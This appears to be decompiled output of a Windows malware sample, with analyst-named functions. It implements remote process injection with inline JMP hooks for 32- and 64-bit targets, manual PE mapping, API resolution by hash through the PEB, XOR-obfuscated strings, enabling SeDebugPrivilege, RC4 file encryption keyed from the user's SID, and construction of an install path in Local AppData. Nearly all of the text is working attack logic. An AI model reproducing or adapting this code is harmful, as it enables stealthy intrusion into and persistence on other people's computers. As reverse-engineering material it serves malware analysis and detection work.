  undefined4 *in_EAX;
  int iVar1;
  undefined4 uVar2;
  int iStack_2c;
  short sStack_28;
  undefined1 local_24 [36];
  
  uVar2 = *in_EAX;
  (*pGetNativeSystemInfo)(local_24);
  if (sStack_28 == 0) {
LAB_00401b37:
    uVar2 = 0;
  }
  else {
    iStack_2c = 0;
    if (pIsWow64Process != (code *)0x0) {
      iVar1 = (*pIsWow64Process)(uVar2,&iStack_2c);
      if ((iVar1 != 0) && (iStack_2c != 0)) goto LAB_00401b37;
    }
    uVar2 = 9;
  }
  in_EAX[6] = uVar2;
  iVar1 = PrepareModule();
  if (iVar1 != 0) {
    iVar1 = (*pVirtualAllocEx)(*in_EAX,0,in_EAX[5],0x3000,0x40);
    in_EAX[2] = iVar1;
    in_EAX[3] = iVar1 >> 0x1f;
    if (iVar1 != 0) {
      iVar1 = (*pVirtualAlloc)(0,in_EAX[5],0x3000,4);
      in_EAX[4] = iVar1;
      if (iVar1 != 0) {
        MapModule();
        return 1;
      }
      (*pVirtualFreeEx)(*in_EAX,in_EAX[2],0,0x8000);
    }
    uVar2 = (*pGetProcessHeap)(0,in_EAX[1]);
    (*pHeapFree)(uVar2);
  }
  return 0;
}



undefined4 AllocRemote64(void)

{
  undefined4 *in_EAX;
  int iVar1;
  undefined4 uVar2;
  uint uVar3;
  bool bVar4;
  longlong lVar5;
  uint uStack_74;
  int iStack_70;
  undefined8 uStack_6c;
  undefined8 uStack_64;
  uint uStack_5c;
  undefined4 uStack_58;
  undefined8 uStack_54;
  int iStack_48;
  short sStack_44;
  undefined1 local_40 [20];
  uint uStack_2c;
  int iStack_28;
  int iStack_24;
  
  uVar2 = *in_EAX;
  (*pGetNativeSystemInfo)(local_40);
  if ((sStack_44 == 0) ||
     (((uStack_74 = 0, pIsWow64Process != (code *)0x0 &&
       (iVar1 = (*pIsWow64Process)(uVar2,&uStack_74), iVar1 != 0)) && (uStack_74 != 0)))) {
    uVar2 = 0;
  }
  else {
    uVar2 = 9;
  }
  in_EAX[6] = uVar2;
  iVar1 = PrepareModule();
  if (iVar1 == 0) {
    return 0;
  }
  lVar5 = X64Stub1();
  iStack_48 = (int)((ulonglong)lVar5 >> 0x20);
  uVar3 = (uint)lVar5;
  if (lVar5 != 0) {
    uStack_6c = X64Stub2();
    uStack_64 = X64Stub2();
    uStack_54 = X64Stub2();
    if (((uStack_6c != 0) && (uStack_64 != 0)) && (uStack_54 != 0)) {
      uStack_74 = uVar3 + 0xfc000000;
      iStack_70 = iStack_48 + -1 + (uint)(0x3ffffff < uVar3);
      do {
        if (((iStack_70 == 0) && (uStack_74 < 0x10001)) ||
           ((iStack_48 - iStack_70 != (uint)(uVar3 < uStack_74) || (0x3fffffff < uVar3 - uStack_74))
           )) goto LAB_00401dd9;
        iVar1 = X64Stub3();
        if (iVar1 < 0) goto LAB_00401dd9;
        if ((iStack_24 == 0x10000) && ((iStack_28 != 0 || ((uint)in_EAX[5] <= uStack_2c)))) {
          uStack_58 = 0;
          uStack_5c = in_EAX[5];
          iVar1 = X64Stub3();
          if (-1 < iVar1) goto LAB_00401dcb;
        }
        bVar4 = 0xffff < uStack_74;
        uStack_74 = uStack_74 - 0x10000;
        iStack_70 = iStack_70 + -1 + (uint)bVar4;
      } while( true );
    }
  }
LAB_00401e44:
  uVar2 = (*pGetProcessHeap)(0,in_EAX[1]);
  (*pHeapFree)(uVar2);
  return 0;
LAB_00401dcb:
  in_EAX[2] = uStack_74;
  in_EAX[3] = iStack_70;
LAB_00401dd9:
  if (in_EAX[2] != 0 || in_EAX[3] != 0) {
    iVar1 = (*pVirtualAlloc)(0,in_EAX[5],0x3000,4);
    in_EAX[4] = iVar1;
    if (iVar1 != 0) {
      MapModule();
      return 1;
    }
    uStack_5c = 0;
    uStack_58 = 0;
    X64Stub3();
  }
  goto LAB_00401e44;
}



void __cdecl InjectHook32(undefined4 param_1)

{
  int *piVar1;
  byte bVar2;
  int iVar3;
  int iVar4;
  int iVar5;
  undefined4 uVar6;
  undefined4 unaff_EBX;
  uint uVar7;
  undefined4 unaff_ESI;
  uint uVar8;
  uint uVar9;
  undefined4 uStack_74;
  int iStack_5c;
  int local_40;
  char cStack_3a;
  uint uStack_1b;
  undefined1 auStack_10 [16];
  
  uStack_74 = 0x401e80;
  iVar4 = AllocRemote32();
  if (iVar4 != 0) {
    uStack_74 = 0x20;
    (*pmemset)(local_40 + 0x50,0);
    iVar4 = *(int *)(g_pModuleBlob + 0x14);
    uStack_74 = 0;
    iVar5 = (*pReadProcessMemory)(param_1,iVar4,local_40 + 0x30,0x10);
    if (iVar5 != 0) {
      (*pmemcpy)(local_40 + 0x50,local_40 + 0x30,0x10);
      bVar2 = *(byte *)(local_40 + 0x6e);
      while (bVar2 < 5) {
        uVar8 = (uint)*(byte *)(local_40 + 0x6e);
        Hde32Disasm((ushort *)(uVar8 + 0x50 + local_40));
        if ((uStack_1b & 0x1000) != 0) goto LAB_0040200c;
        if (cStack_3a == -0x17) {
          piVar1 = (int *)(uVar8 + 0x51 + local_40);
          *piVar1 = *piVar1 + ((iVar4 - uVar8) - iStack_5c) + -0x50;
        }
        *(char *)(local_40 + 0x6e) = *(char *)(local_40 + 0x6e) + (char)local_40;
        bVar2 = *(byte *)(local_40 + 0x6e);
      }
      bVar2 = *(byte *)(local_40 + 0x6e);
      *(byte *)(local_40 + 0x4e) = bVar2;
      *(int *)(bVar2 + 0x51 + local_40) = (iVar4 - iStack_5c) + -0x55;
      uVar8 = g_moduleBlobSize + 0xfff;
      *(undefined1 *)(bVar2 + 0x50 + local_40) = 0xe9;
      uVar9 = uVar8 & 0xfffff000;
      iVar5 = uVar9 + local_40;
      iVar3 = *(int *)(*(int *)(iVar5 + 0x3c) + iVar5 + 0x78);
      if ((iVar3 == 0) ||
         (uVar7 = 2 - *(int *)(iVar3 + 0x10 + iVar5), *(uint *)(iVar3 + 0x14 + iVar5) <= uVar7)) {
        uVar6 = 0;
      }
      else {
        uVar6 = *(undefined4 *)(*(int *)(iVar3 + 0x1c + iVar5) + uVar7 * 4 + iVar5);
      }
      uStack_74 = CONCAT31((((uint3)uVar8 & 0xfff000) - (int3)iVar4) + (int3)iStack_5c + -5 +
                           (int3)uVar6,0xe9);
      iVar3 = *(int *)(*(int *)(iVar5 + 0x3c) + iVar5 + 0x78);
      if ((iVar3 == 0) ||
         (uVar8 = 1 - *(int *)(iVar3 + 0x10 + iVar5), *(uint *)(iVar3 + 0x14 + iVar5) <= uVar8)) {
        iVar5 = 0;
      }
      else {
        iVar5 = *(int *)(*(int *)(iVar3 + 0x1c + iVar5) + uVar8 * 4 + iVar5);
      }
      *(int *)(uVar9 + iVar5 + local_40) = iStack_5c;
      iVar5 = (*pWriteProcessMemory)(unaff_EBX,iStack_5c,local_40,param_1,0);
      if ((iVar5 != 0) && (iVar5 = (*pVirtualProtectEx)(unaff_EBX,iVar4,5,0x40,auStack_10), iVar5 != 0))
      {
        (*pWriteProcessMemory)(unaff_EBX,iVar4,&uStack_74,5,0);
      }
    }
LAB_0040200c:
    (*pVirtualFree)(local_40,0,0x8000);
    uVar6 = (*pGetProcessHeap)(0,unaff_ESI);
    (*pHeapFree)(uVar6);
  }
  return;
}



void __cdecl InjectHook64(undefined4 param_1)

{
  int iVar1;
  int *piVar2;
  undefined1 *puVar3;
  byte bVar4;
  int iVar5;
  int iVar6;
  int iVar7;
  undefined4 uVar8;
  uint uVar9;
  longlong lVar10;
  longlong lVar11;
  undefined4 local_78 [2];
  int iStack_70;
  undefined4 uStack_6c;
  int iStack_68;
  undefined4 uStack_5c;
  undefined4 uStack_54;
  longlong lStack_50;
  int iStack_48;
  undefined4 uStack_44;
  undefined1 uStack_3c;
  int iStack_3b;
  char cStack_2c;
  char cStack_21;
  uint uStack_7;
  
  (*pmemset)(local_78,0,0x20);
  uStack_5c = 0;
  local_78[0] = param_1;
  iVar5 = AllocRemote64();
  if (iVar5 != 0) {
    uStack_54 = *(undefined4 *)(g_pModuleBlob + 0x2c);
    iVar5 = *(int *)(g_pModuleBlob + 0x28);
    X64Stub1();
    lVar10 = X64Stub2();
    lVar11 = X64Stub2();
    lStack_50 = X64Stub2();
    iVar7 = iStack_68;
    if (((lVar10 != 0) && (lVar11 != 0)) && (lStack_50 != 0)) {
      iVar1 = iStack_68 + 0x50;
      (*pmemset)(iVar1,0,0x20);
      iVar6 = X64Stub3();
      if (-1 < iVar6) {
        (*pmemcpy)(iVar1,iVar7 + 0x30,0x10);
        bVar4 = *(byte *)(iVar7 + 0x6e);
        while (bVar4 < 5) {
          uVar9 = (uint)*(byte *)(iVar7 + 0x6e);
          Hde64Disasm((byte *)(iVar7 + 0x50 + uVar9));
          if ((uStack_7 & 0x1000) != 0) goto LAB_00402332;
          if (cStack_21 == -1) {
            if (*(char *)(iVar7 + 0x51 + uVar9) == '%') {
              piVar2 = (int *)(iVar7 + 0x52 + uVar9);
              *piVar2 = *piVar2 + ((iVar5 - uVar9) - iStack_70) + -0x50;
            }
          }
          else if (cStack_21 == -0x17) {
            piVar2 = (int *)(iVar7 + 0x51 + uVar9);
            *piVar2 = *piVar2 + ((iVar5 - uVar9) - iStack_70) + -0x50;
          }
          *(char *)(iVar7 + 0x6e) = *(char *)(iVar7 + 0x6e) + cStack_2c;
          bVar4 = *(byte *)(iVar7 + 0x6e);
        }
        bVar4 = *(byte *)(iVar7 + 0x6e);
        *(byte *)(iVar7 + 0x4e) = bVar4;
        iVar1 = g_moduleBlobSize;
        puVar3 = (undefined1 *)(bVar4 + 0x50 + iVar7);
        *puVar3 = 0xe9;
        *(int *)(puVar3 + 1) = (iVar5 - iStack_70) + -0x55;
        uStack_3c = 0xe9;
        iVar7 = GetExportByOrdinal((uint)bVar4,2);
        iStack_3b = ((iVar1 + 0xfffU & 0xfffff000) - iVar5) + -5 + iVar7 + iStack_70;
        iVar7 = GetExportByOrdinal(iStack_3b,1);
        iVar7 = iVar7 + (iVar1 + 0xfffU & 0xfffff000);
        *(int *)(iVar7 + iStack_68) = iStack_70;
        *(undefined4 *)(iVar7 + 4 + iStack_68) = uStack_6c;
        iVar7 = X64Stub3();
        if (-1 < iVar7) {
          uStack_44 = uStack_54;
          iStack_48 = iVar5;
          iVar5 = X64Stub3();
          if (-1 < iVar5) {
            X64Stub3();
          }
        }
      }
    }
LAB_00402332:
    (*pVirtualFree)(iStack_68,0,0x8000);
    uVar8 = (*pGetProcessHeap)(0,(int)lVar11);
    (*pHeapFree)(uVar8);
  }
  return;
}



void InjectProcess(void)

{
  undefined4 unaff_ESI;
  short sStack_28;
  undefined1 local_24 [36];
  
  (*pGetNativeSystemInfo)(local_24);
  if (sStack_28 == 0) {
    InjectHook32(unaff_ESI);
    return;
  }
  if (pIsWow64Process != (code *)0x0) {
    (*pIsWow64Process)();
  }
  InjectHook64(unaff_ESI);
  return;
}



undefined4 CopyFileRc4(void)

{
  int iVar1;
  int iVar2;
  int iVar3;
  undefined4 uVar4;
  undefined4 **ppuVar5;
  int iStack_174;
  int iStack_170;
  undefined4 uStack_16c;
  undefined4 *puStack_168;
  int iStack_164;
  undefined4 *puStack_160;
  undefined1 *puStack_15c;
  int iStack_158;
  int iStack_154;
  undefined4 uStack_150;
  undefined4 uStack_14c;
  undefined4 uStack_148;
  undefined4 uStack_144;
  undefined4 uStack_140;
  undefined4 uStack_13c;
  int iStack_18;
  
  uVar4 = 0;
  iVar1 = (*pCreateFileW)();
  if (iVar1 != -1) {
    uStack_13c = 0;
    uStack_140 = 0x80;
    uStack_144 = 2;
    uStack_148 = 0;
    uStack_14c = 0;
    uStack_150 = 0x40000000;
    iStack_154 = iStack_18;
    iStack_158 = 0x402415;
    iVar2 = (*pCreateFileW)();
    if (iVar2 != -1) {
      iStack_158 = 0x102;
      puStack_160 = &uStack_13c;
      puStack_15c = &g_rc4State;
      iStack_164 = 0x402435;
      (*pmemcpy)();
      iStack_158 = 0x4000;
      puStack_15c = (undefined1 *)0x8;
      puStack_160 = (undefined4 *)0x402445;
      puStack_160 = (undefined4 *)(*pGetProcessHeap)();
      iStack_164 = 0x40244c;
      iVar3 = (*pHeapAlloc)();
      if (iVar3 != 0) {
        iStack_164 = 0;
        puStack_168 = &uStack_14c;
        uStack_16c = 0x4000;
        uStack_150 = 0x4000;
        uStack_14c = 0;
        iStack_174 = iVar1;
        iStack_170 = iVar3;
        iStack_154 = iVar3;
        iVar3 = (*pReadFile)();
        while ((iVar3 != 0 && (puStack_160 != (undefined4 *)0x0))) {
          Rc4Crypt((int)puStack_168,(uint)puStack_160);
          uVar4 = 0;
          ppuVar5 = &puStack_160;
          (*pWriteFile)(iVar2,puStack_168,puStack_160,ppuVar5,0);
          iVar3 = (*pReadFile)(iVar1,ppuVar5,uVar4,&iStack_174,0);
        }
        uVar4 = (*pGetProcessHeap)(0,puStack_168);
        (*pHeapFree)(uVar4);
      }
      uVar4 = 1;
      puStack_168 = (undefined4 *)0x4024ee;
      iStack_164 = iVar2;
      (*pCloseHandle)();
    }
    puStack_15c = (undefined1 *)0x4024f5;
    iStack_158 = iVar1;
    (*pCloseHandle)();
  }
  return uVar4;
}



char ** ResolveForwarder(void)

{
  char cVar1;
  char *in_EAX;
  char *pcVar2;
  undefined4 unaff_EDI;
  char **ppcVar3;
  undefined1 *puStack_68;
  char *pcStack_64;
  undefined4 local_58 [2];
  undefined1 local_50 [16];
  char local_40 [64];
  
  cVar1 = *in_EAX;
  pcVar2 = local_40;
  do {
    if (cVar1 == '\0') {
LAB_00402534:
      pcStack_64 = local_40;
      puStack_68 = local_50;
      local_58[0] = 0;
      cVar1 = (*DAT_0040e6bc)();
      if (cVar1 != '\0') {
        (*pLdrGetDllHandle)(0,0,local_58,local_58 + -2);
        (*pRtlFreeUnicodeString)(&puStack_68);
      }
      (*pRtlInitAnsiString)(local_50,in_EAX + 1);
      ppcVar3 = &pcStack_64;
      (*pLdrGetProcedureAddress)(unaff_EDI,local_58,0);
      return ppcVar3;
    }
    if (cVar1 == '.') {
      *pcVar2 = '\0';
      goto LAB_00402534;
    }
    in_EAX = in_EAX + 1;
    *pcVar2 = cVar1;
    cVar1 = *in_EAX;
    pcVar2 = pcVar2 + 1;
  } while( true );
}



void __cdecl ResolveApiByHash(int param_1,uint param_2,int param_3)

{
  int *piVar1;
  char cVar2;
  int iVar3;
  int iVar4;
  char *pcVar5;
  char *pcVar6;
  char *pcVar7;
  char **ppcVar8;
  uint uVar9;
  uint uVar10;
  char *pcVar11;
  char **ppcVar12;
  int unaff_EDI;
  
  piVar1 = (int *)(*(int *)(unaff_EDI + 0x3c) + 0x78 + unaff_EDI);
  iVar3 = *piVar1;
  iVar4 = *(int *)(iVar3 + 0x1c + unaff_EDI);
  ppcVar12 = (char **)(iVar3 + unaff_EDI);
  pcVar5 = ppcVar12[8];
  pcVar6 = ppcVar12[9];
  pcVar11 = (char *)0x0;
  if (ppcVar12[6] != (char *)0x0) {
    do {
      pcVar7 = (char *)(*(int *)(pcVar5 + (int)pcVar11 * 4 + unaff_EDI) + unaff_EDI);
      uVar9 = 0;
      cVar2 = *(char *)(*(int *)(pcVar5 + (int)pcVar11 * 4 + unaff_EDI) + unaff_EDI);
      while (cVar2 != '\0') {
        pcVar7 = pcVar7 + 1;
        uVar9 = uVar9 * 0x19660d + 0x3c6ef35f + (int)cVar2;
        cVar2 = *pcVar7;
      }
      uVar10 = 0;
      if (param_2 != 0) {
        do {
          if (*(uint *)(param_1 + uVar10 * 4) == (uVar9 ^ 0x8d51cb92)) {
            ppcVar8 = (char **)(*(int *)(iVar4 + unaff_EDI +
                                        (uint)*(ushort *)(pcVar6 + (int)pcVar11 * 2 + unaff_EDI) * 4
                                        ) + unaff_EDI);
            if ((ppcVar12 <= ppcVar8) && (ppcVar8 < (char **)(piVar1[1] + (int)ppcVar12))) {
              ppcVar8 = ResolveForwarder();
            }
            *(char ***)(param_3 + uVar10 * 4) = ppcVar8;
            break;
          }
          uVar10 = uVar10 + 1;
        } while (uVar10 < param_2);
      }
      pcVar11 = pcVar11 + 1;
    } while (pcVar11 < ppcVar12[6]);
  }
  return;
}



bool LoadAdvapi32(void)

{
  undefined4 uVar1;
  byte *pbVar2;
  uint uVar3;
  uint uVar4;
  byte *pbVar5;
  int iVar6;
  
  uVar1 = (*pGetProcessHeap)(8,0xd);
  pbVar2 = (byte *)(*pHeapAlloc)(uVar1);
  if (pbVar2 == (byte *)0x0) {
    pbVar2 = (byte *)0x0;
  }
  else {
    uVar3 = 0;
    iVar6 = 2;
    pbVar5 = pbVar2;
    do {
      uVar4 = uVar3 + 1;
      *pbVar5 = pbVar5[(int)&g_enc_advapi32 - (int)pbVar2] ^ (&g_xorKey21)[uVar3];
      if (0x14 < uVar4) {
        uVar4 = 0;
      }
      uVar3 = uVar4 + 1;
      pbVar5[1] = pbVar5[(int)&DAT_00406455 - (int)pbVar2] ^ (&g_xorKey21)[uVar4];
      if (0x14 < uVar3) {
        uVar3 = 0;
      }
      uVar4 = uVar3 + 1;
      pbVar5[2] = pbVar5[(int)&DAT_00406456 - (int)pbVar2] ^ (&g_xorKey21)[uVar3];
      if (0x14 < uVar4) {
        uVar4 = 0;
      }
      uVar3 = uVar4 + 1;
      pbVar5[3] = pbVar5[(int)&DAT_00406457 - (int)pbVar2] ^ (&g_xorKey21)[uVar4];
      if (0x14 < uVar3) {
        uVar3 = 0;
      }
      uVar4 = uVar3 + 1;
      pbVar5[4] = pbVar5[(int)&DAT_00406458 - (int)pbVar2] ^ (&g_xorKey21)[uVar3];
      if (0x14 < uVar4) {
        uVar4 = 0;
      }
      uVar3 = uVar4 + 1;
      pbVar5[5] = pbVar5[(int)&DAT_00406459 - (int)pbVar2] ^ (&g_xorKey21)[uVar4];
      if (0x14 < uVar3) {
        uVar3 = 0;
      }
      pbVar5 = pbVar5 + 6;
      iVar6 = iVar6 + -1;
    } while (iVar6 != 0);
  }
  iVar6 = (*pLoadLibraryA)(pbVar2);
  if (iVar6 != 0) {
    ResolveApiByHash(0x406938,0x1d,0x40e728);
  }
  uVar1 = (*pGetProcessHeap)(0,pbVar2);
  (*pHeapFree)(uVar1);
  return iVar6 != 0;
}



void __cdecl CopySections(int param_1)

{
  uint uVar1;
  int iVar2;
  uint uVar3;
  int unaff_EDI;
  
  iVar2 = *(int *)(unaff_EDI + 0x3c) + unaff_EDI;
  uVar3 = *(ushort *)(*(int *)(unaff_EDI + 0x3c) + 0x14 + unaff_EDI) + 0x18 + iVar2;
  uVar1 = uVar3 + (uint)*(ushort *)(iVar2 + 6) * 0x28;
  for (; uVar3 < uVar1; uVar3 = uVar3 + 0x28) {
    if (*(int *)(uVar3 + 0x10) != 0) {
      (*pmemcpy)(*(int *)(uVar3 + 0xc) + param_1,*(int *)(uVar3 + 0x14) + unaff_EDI,
                      *(int *)(uVar3 + 0x10));
    }
  }
  return;
}



void __fastcall ApplyRelocs32(int param_1)

{
  int iVar1;
  int iVar2;
  int iVar3;
  int *piVar4;
  int *piVar5;
  int *piVar6;
  ushort *puVar7;
  int unaff_ESI;
  
  iVar1 = *(int *)(*(int *)(unaff_ESI + 0x3c) + 0xa0 + unaff_ESI);
  iVar3 = *(int *)(unaff_ESI + 0x3c) + unaff_ESI;
  if (iVar1 != 0) {
    iVar2 = *(int *)(iVar3 + 0x34);
    piVar6 = (int *)(iVar1 + unaff_ESI);
    piVar4 = (int *)(*(int *)(iVar3 + 0xa4) + (int)piVar6);
    for (; piVar6 < piVar4; piVar6 = (int *)((int)piVar6 + piVar6[1])) {
      iVar1 = piVar6[1];
      for (puVar7 = (ushort *)(piVar6 + 2); puVar7 < (ushort *)(iVar1 + (int)piVar6);
          puVar7 = puVar7 + 1) {
        if ((*puVar7 & 0xfffff000) == 0x3000) {
          piVar5 = (int *)((*puVar7 & 0xfff) + *piVar6 + unaff_ESI);
          *piVar5 = *piVar5 + (param_1 - iVar2);
        }
      }
    }
  }
  return;
}



void __cdecl ApplyRelocs64(int param_1,uint param_2,int param_3)

{
  uint uVar1;
  int iVar2;
  uint uVar3;
  int iVar4;
  int iVar5;
  int *piVar6;
  uint *puVar7;
  int *piVar8;
  ushort *puVar9;
  uint uVar10;
  
  iVar2 = *(int *)(*(int *)(param_1 + 0x3c) + 0xb0 + param_1);
  iVar5 = *(int *)(param_1 + 0x3c) + param_1;
  if (iVar2 != 0) {
    uVar3 = *(uint *)(iVar5 + 0x30);
    uVar10 = param_2 - *(uint *)(iVar5 + 0x30);
    iVar4 = *(int *)(iVar5 + 0x34);
    piVar8 = (int *)(iVar2 + param_1);
    piVar6 = (int *)(*(int *)(iVar5 + 0xb4) + (int)piVar8);
    for (; piVar8 < piVar6; piVar8 = (int *)((int)piVar8 + piVar8[1])) {
      iVar2 = piVar8[1];
      for (puVar9 = (ushort *)(piVar8 + 2); puVar9 < (ushort *)(iVar2 + (int)piVar8);
          puVar9 = puVar9 + 1) {
        if ((*puVar9 & 0xfffff000) == 0xa000) {
          puVar7 = (uint *)((*puVar9 & 0xfff) + *piVar8 + param_1);
          uVar1 = *puVar7;
          *puVar7 = *puVar7 + uVar10;
          puVar7[1] = puVar7[1] + ((param_3 - iVar4) - (uint)(param_2 < uVar3)) +
                      (uint)CARRY4(uVar1,uVar10);
        }
      }
    }
  }
  return;
}



undefined4 __fastcall GetExportByOrdinal(undefined4 param_1,int param_2)

{
  int iVar1;
  int in_EAX;
  uint uVar2;
  
  iVar1 = *(int *)(*(int *)(in_EAX + 0x3c) + in_EAX + 0x88);
  if ((iVar1 == 0) ||
     (uVar2 = param_2 - *(int *)(iVar1 + 0x10 + in_EAX), *(uint *)(iVar1 + 0x14 + in_EAX) <= uVar2))
  {
    return 0;
  }
  return *(undefined4 *)(*(int *)(iVar1 + 0x1c + in_EAX) + uVar2 * 4 + in_EAX);
}



int GetModuleByHash(void)

{
  ushort uVar1;
  int *piVar2;
  uint uVar3;
  ushort *puVar4;
  int iVar5;
  int unaff_EDI;
  
  piVar2 = *(int **)(*(int *)((int)ProcessEnvironmentBlock + 0xc) + 0xc);
  iVar5 = piVar2[6];
  while (iVar5 != 0) {
    puVar4 = (ushort *)piVar2[0xc];
    iVar5 = 0;
    uVar1 = *puVar4;
    while (uVar1 != 0) {
      if ((uVar1 < 0x41) || (0x5a < uVar1)) {
        uVar3 = (uint)uVar1;
      }
      else {
        uVar3 = uVar1 + 0x20;
      }
      puVar4 = puVar4 + 1;
      iVar5 = iVar5 * 0x19660d + 0x3c6ef35f + uVar3;
      uVar1 = *puVar4;
    }
    if (iVar5 == unaff_EDI) break;
    piVar2 = (int *)*piVar2;
    iVar5 = piVar2[6];
  }
  return piVar2[6];
}



int GetTokenUser(void)

{
  int iVar1;
  undefined4 uVar2;
  int iVar3;
  undefined4 uVar4;
  undefined4 uStack_24;
  undefined4 uStack_20;
  undefined1 **ppuStack_1c;
  undefined4 uStack_14;
  undefined1 *puStack_10;
  undefined4 local_8 [2];
  
  puStack_10 = (undefined1 *)local_8;
  uStack_14 = 0x18;
  iVar3 = 0;
  local_8[0] = 0;
  ppuStack_1c = (undefined1 **)0x4029c8;
  iVar1 = (*pOpenProcessToken)();
  if (iVar1 != 0) {
    ppuStack_1c = &puStack_10;
    uStack_20 = 0;
    uStack_24 = 0;
    uVar4 = 1;
    iVar1 = (*pGetTokenInformation)(uStack_14,1);
    if (iVar1 == 0) {
      iVar1 = (*pGetLastError)();
      if (iVar1 == 0x7a) {
        uVar2 = (*pGetProcessHeap)(8,uStack_24);
        iVar3 = (*pHeapAlloc)(uVar2);
        if (iVar3 != 0) {
          iVar1 = (*pGetTokenInformation)(uVar4,1,iVar3,uStack_24,&uStack_24);
          if (iVar1 == 0) {
            uVar2 = (*pGetProcessHeap)(0,iVar3);
            (*pHeapFree)(uVar2);
            iVar3 = 0;
          }
        }
      }
    }
    (*pCloseHandle)(uVar4);
  }
  return iVar3;
}



void EnableSeDebugPrivilege(void)

{
  int iVar1;
  undefined4 uVar2;
  undefined4 **ppuStack_2c;
  undefined4 uStack_28;
  undefined4 *puStack_24;
  undefined4 uStack_20;
  undefined4 *apuStack_1c [2];
  undefined4 local_14 [2];
  undefined4 uStack_c;
  
  apuStack_1c[0] = local_14;
  uStack_20 = 0;
  puStack_24 = (undefined4 *)0x20;
  uStack_28 = 0x402a62;
  uStack_28 = (*pGetCurrentThread)();
  ppuStack_2c = (undefined4 **)0x402a69;
  iVar1 = (*pOpenThreadToken)();
  if (iVar1 == 0) {
    ppuStack_2c = &puStack_24;
    uVar2 = (*pGetCurrentProcess)(0x20);
    iVar1 = (*pOpenProcessToken)(uVar2);
    if (iVar1 == 0) {
      return;
    }
  }
  ppuStack_2c = apuStack_1c;
  uStack_20 = 1;
  local_14[0] = 2;
  iVar1 = (*pLookupPrivilegeValueW)(0,uStack_c);
  if (iVar1 != 0) {
    (*pAdjustTokenPrivileges)(uStack_c,0,&ppuStack_2c,0,0,0);
  }
  (*pCloseHandle)(uStack_c);
  return;
}



void DeriveRc4Key(void)

{
  byte *pbVar1;
  int *piVar2;
  uint uVar3;
  undefined4 uVar4;
  uint uVar5;
  undefined4 extraout_ECX;
  uint uVar6;
  undefined1 auStack_80 [128];
  
  (*pGetCurrentProcess)();
  piVar2 = (int *)GetTokenUser();
  if (piVar2 != (int *)0x0) {
    uVar3 = (*pGetLengthSid)(*piVar2);
    uVar6 = 0;
    if (uVar3 != 0) {
      do {
        uVar5 = g_sidHash ^ g_sidHash << 4;
        uVar5 = uVar5 ^ uVar5 << 8;
        pbVar1 = (byte *)(*piVar2 + uVar6);
        uVar6 = uVar6 + 1;
        g_sidHash = uVar5 ^ (uint)*pbVar1 ^ uVar5 << 0xc;
      } while (uVar6 < uVar3);
    }
    uVar4 = (*pGetProcessHeap)(0,piVar2);
    (*pHeapFree)(uVar4);
  }
  uVar3 = (*p_snprintf)(auStack_80,0x80,"%x%d%d%d",g_sidHash ^ 0xdf61b003,
                          g_sidHash ^ 0xfb28995a,g_sidHash ^ 0xc0521998,
                          g_sidHash ^ 0x24e3bc1f);
  Rc4Init(extraout_ECX,(int)auStack_80,uVar3);
  return;
}



uint GetLocalAppDataPath(void)

{
  byte *pbVar1;
  undefined4 uVar2;
  byte *pbVar3;
  code *pcVar4;
  uint uVar5;
  byte *pbVar6;
  uint uVar7;
  int iVar8;
  uint unaff_ESI;
  int unaff_EDI;
  byte *pbVar9;
  
  pbVar9 = (byte *)0xc;
  uVar7 = 0;
  uVar2 = (*pGetProcessHeap)(8,0xc);
  pbVar3 = (byte *)(*pHeapAlloc)(uVar2);
  if (pbVar3 == (byte *)0x0) {
    pbVar3 = (byte *)0x0;
  }
  else {
    uVar5 = 0;
    iVar8 = 0xb;
    pbVar6 = pbVar3;
    do {
      pbVar1 = &g_xorKey21 + uVar5;
      uVar5 = uVar5 + 1;
      *pbVar6 = pbVar6[(int)&g_enc_shell32 - (int)pbVar3] ^ *pbVar1;
      if (0x14 < uVar5) {
        uVar5 = 0;
      }
      pbVar6 = pbVar6 + 1;
      iVar8 = iVar8 + -1;
    } while (iVar8 != 0);
  }
  uVar2 = (*pGetProcessHeap)(8,0x11);
  pbVar6 = (byte *)(*pHeapAlloc)(uVar2);
  if (pbVar6 == (byte *)0x0) {
    pbVar6 = (byte *)0x0;
  }
  else {
    uVar7 = 0;
    unaff_EDI = (int)&DAT_00406493 - (int)pbVar6;
    iVar8 = 4;
    pbVar3 = pbVar6;
    do {
      uVar5 = uVar7 + 1;
      *pbVar3 = pbVar3[(int)&g_enc_SHGetFolderPathW - (int)pbVar6] ^ (&g_xorKey21)[uVar7];
      if (0x14 < uVar5) {
        uVar5 = 0;
      }
      uVar7 = uVar5 + 1;
      pbVar3[1] = pbVar3[(int)&DAT_00406491 - (int)pbVar6] ^ (&g_xorKey21)[uVar5];
      if (0x14 < uVar7) {
        uVar7 = 0;
      }
      uVar5 = uVar7 + 1;
      pbVar3[2] = pbVar3[(int)&DAT_00406492 - (int)pbVar6] ^ (&g_xorKey21)[uVar7];
      if (0x14 < uVar5) {
        uVar5 = 0;
      }
      uVar7 = uVar5 + 1;
      pbVar3[3] = pbVar3[unaff_EDI] ^ (&g_xorKey21)[uVar5];
      if (0x14 < uVar7) {
        uVar7 = 0;
      }
      pbVar3 = pbVar3 + 4;
      iVar8 = iVar8 + -1;
    } while (iVar8 != 0);
    uVar7 = unaff_ESI;
    pbVar3 = pbVar9;
  }
  iVar8 = (*pLoadLibraryA)(pbVar3);
  if (iVar8 != 0) {
    pcVar4 = (code *)(*pGetProcAddress)(iVar8,pbVar6);
    iVar8 = (*pcVar4)(0,0x801c,0,0,unaff_EDI);
    uVar7 = (uint)(-1 < iVar8);
  }
  uVar2 = (*pGetProcessHeap)(0,pbVar3);
  (*pHeapFree)(uVar2);
  uVar2 = (*pGetProcessHeap)(0,pbVar6);
  (*pHeapFree)(uVar2);
  return uVar7;
}



bool BuildInstallPath(void)

{
  byte *pbVar1;
  undefined4 uVar2;
  int iVar3;
  int iVar4;
  uint uVar5;
  uint uVar6;
  
  GetLocalAppDataPath();
  uVar2 = (*pGetProcessHeap)(8,0x4c);
  iVar3 = (*pHeapAlloc)(uVar2);
  if (iVar3 == 0) {
    iVar3 = 0;
  }
  else {
    uVar6 = 0;
    uVar5 = 0;
    do {
      pbVar1 = &g_xorKey21 + uVar5;
      uVar5 = uVar5 + 1;
      *(ushort *)(iVar3 + uVar6 * 2) = (ushort)(*pbVar1 ^ (&g_enc_fmtInstallPath)[uVar6]);
      if (0x14 < uVar5) {
        uVar5 = 0;
      }
      uVar6 = uVar6 + 1;
    } while (uVar6 < 0x25);
  }
  iVar4 = (*p_snwprintf)();
  uVar2 = (*pGetProcessHeap)(0,iVar3);
  (*pHeapFree)(uVar2);
  return 0 < iVar4;
}



